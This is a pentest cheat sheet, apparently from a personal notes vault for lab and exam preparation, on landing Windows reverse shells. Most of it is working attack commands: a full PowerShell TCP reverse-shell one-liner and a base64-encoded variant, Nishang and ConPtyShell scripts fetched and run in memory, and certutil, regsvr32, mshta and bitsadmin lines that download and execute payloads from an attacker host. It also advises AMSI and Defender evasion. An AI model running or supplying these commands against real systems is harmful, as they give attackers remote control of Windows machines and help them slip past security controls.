# 🪟 Windows Shells — PowerShell · Nishang · ConPtyShell · LOLBins
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ SHELLS_HUB]]  ·  [[🔄 00_Shell_Workflow]]

> [!TLDR]
> **WHEN:** RCE on Windows (web app, service, deserialization, macro) and you need a callback that survives AV and gives a usable console.
> **FLOW:** PICK METHOD (one-liner → `-enc` → Nishang → ConPty) → HOST PAYLOAD → TRIGGER → CATCH → upgrade
> **PRIMARY CHECKS:** which PowerShell/CLR is present · is AMSI/Defender on · egress port open (443/80/53)
> **GOAL:** Reliable interactive Windows access despite Defender/AMSI and constrained environments.

---

## 🎯 OBJECTIVE
Land and keep a Windows shell using native PowerShell, staged Nishang/ConPty payloads, or LOLBins when PowerShell is locked down.

---

# 💥 01 — POWERSHELL ONE-LINER (inline)
> [!example] Scenario — RCE where you control a command string
```powershell
powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('10.10.14.1',443);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sr=([Text.Encoding]::ASCII).GetBytes($sb2);$s.Write($sr,0,$sr.Length);$s.Flush()}"
```

> [!CHECK] Catch it
> `rlwrap nc -lvnp 443` → you get a `PS ...>` prompt.

---

# 💥 02 — BASE64 `-enc` (beats quoting & many filters)
> [!WHEN] Payload goes through a web param / scheduled task / odd quoting
```bash
# On Kali — build the encoded blob (PowerShell wants UTF-16LE base64)
PAY='$c=New-Object Net.Sockets.TCPClient("10.10.14.1",443);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+"PS>";$sr=([Text.Encoding]::ASCII).GetBytes($sb2);$s.Write($sr,0,$sr.Length);$s.Flush()}'
echo -n "$PAY" | iconv -t UTF-16LE | base64 -w0
```
```powershell
powershell -nop -w hidden -enc <BASE64_BLOB>
```

---

# 💥 03 — NISHANG (staged, downloaded & executed in memory)
> [!example] Scenario — you can reach your Kali HTTP server from the target
```bash
# Kali: prep Invoke-PowerShellTcp.ps1 (Nishang), append the call at the bottom:
#   Invoke-PowerShellTcp -Reverse -IPAddress 10.10.14.1 -Port 443
python3 -m http.server 80
```
```powershell
# Target: fetch + run in memory (no disk write)
IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.1/Invoke-PowerShellTcp.ps1')
# or:
IEX(IWR -UseBasicParsing 'http://10.10.14.1/shell.ps1')
```

> [!WARNING] AMSI / Defender will flag known scripts
> Stock Nishang is heavily signatured. If it dies on download-string, you're likely hitting **AMSI**. Options: obfuscate, use an AMSI bypass (lab-dependent), switch to ConPty, or deliver via `-enc`. See red-team notes → [[white list bypass]] & [[living of the land]].

---

# 💥 04 — CONPTYSHELL (a *real* interactive console)
> [!WHEN] You want arrows/tab/`Ctrl+C` and proper TUI apps on Windows
```bash
# Kali — raw terminal, note size, then listen
stty raw -echo; stty size       # e.g. 38 116
nc -lvnp 443
```
```powershell
# Target
IEX(IWR -UseBasicParsing http://10.10.14.1/Invoke-ConPtyShell.ps1)
Invoke-ConPtyShell 10.10.14.1 443 38 116      # rows cols
```

---

# 💥 05 — LOLBINS (PowerShell blocked / Constrained Language Mode)
> [!WHEN] PowerShell is locked down or logged; live off the land
```cmd
:: Download + exec via certutil
certutil -urlcache -split -f http://10.10.14.1/shell.exe %TEMP%\s.exe & %TEMP%\s.exe
:: regsvr32 scriptlet (AppLocker bypass classic)
regsvr32 /s /n /u /i:http://10.10.14.1/file.sct scrobj.dll
:: mshta
mshta http://10.10.14.1/payload.hta
:: bitsadmin download
bitsadmin /transfer j /download /priority normal http://10.10.14.1/s.exe %TEMP%\s.exe
```
> [!tip] More LOLBins → [[🥷 08_LOLBins-FT]] and the red-team [[living of the land]] notes.

---

# 🧭 06 — "WON'T RUN" TRIAGE
> [!FAILURE]
> | Symptom | Cause | Fix |
> | :--- | :--- | :--- |
> | Dies on `DownloadString` | AMSI/Defender | `-enc`, obfuscate, ConPty, AMSI bypass |
> | "cannot be loaded because running scripts is disabled" | ExecutionPolicy | `powershell -ep bypass` / `-enc` (policy ≠ security boundary) |
> | Commands limited, no `IEX` | Constrained Language Mode | LOLBins, `-enc`, or full-language runspace |
> | No callback at all | egress filtered | move to **443/80/53** |

> [!hubris] ⚖️ Scope
> Authorized targets only. AV-evasion steps here are for labs/exam prep; real engagements have rules of engagement and logging to respect.

---

## 🔗 Related
- 🐉 Linux/one-liners → [[🐉 01_Reverse_Shell_Cheatsheet]]  ·  🔧 Upgrade → [[🔧 02_TTY_Upgrade]]
- 🧱 msfvenom factory → [[🔄 00_Shell_Workflow]]  ·  📤 File transfer → [[🪟 02_Windows]]
- Evasion → [[white list bypass]] · [[living of the land]] · [[🥷 08_LOLBins-FT]]

> [!INFO] 🗂️ Navigation
> 🏛️ [[🏛️ HOME]] · [[🗂️ SHELLS_HUB]] · [[🔄 00_Shell_Workflow]]
